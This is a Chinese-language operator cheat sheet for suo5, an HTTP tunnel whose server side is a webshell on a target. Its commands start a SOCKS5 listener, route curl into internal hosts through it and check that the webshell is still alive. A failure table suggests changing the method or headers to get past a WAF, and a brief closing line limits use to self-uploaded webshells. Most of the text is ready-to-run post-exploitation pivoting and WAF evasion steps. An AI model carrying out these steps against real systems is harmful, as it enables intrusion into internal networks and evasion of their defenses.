# suo5 隧道

## 入口

suo5 是 HTTP 隧道，客户端单文件，服务端一个 webshell。

```bash
suo5.exe -t http://TARGET/shell.jsp -l 1080
```

## 命令

| 目标 | 命令 |
|---|---|
| 起 SOCKS5 | `suo5.exe -t URL -l 1080` |
| 指定 method | `suo5.exe -t URL -l 1080 -m POST` |
| 自定义 header | `suo5.exe -t URL -l 1080 -H "X-Custom: v"` |
| 指定 webshell 类型 | `suo5.exe -t URL -l 1080 -T jsp` |
| 调试 | `suo5.exe -t URL -l 1080 -v` |

```bash
suo5 -c config.json
curl --socks5 127.0.0.1:1080 http://INNER/
```

服务端按 `-t` 选 tomcat 或 spring 形态。

## 判据

| 判据 | 通过标准 |
|---|---|
| 隧道建立 | 输出 `socks5 listening on 127.0.0.1:1080` |
| 流量可用 | `curl --socks5 127.0.0.1:1080 http://TARGET` 返回 200 |
| webshell 存活 | 直连 URL 返回预期内容 |

socks5 能通内网 HTTP 即通。

## 产出

一条隧道命令加一条验证输出。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 404 | webshell 路径错 | 核对上传路径 |
| 403 | WAF 拦 | 换 method 或加 header |
| 连上无流量 | webshell 类型判断错 | 加 `-T` 指定 |
| 断流 | 目标重启或会话超时 | 重连 |

中间件版本不匹配导致回显异常；WAF 拦长连接；超时过短被服务端断开。

## 边界

只在自己上传的 webshell 上用。用完删除。
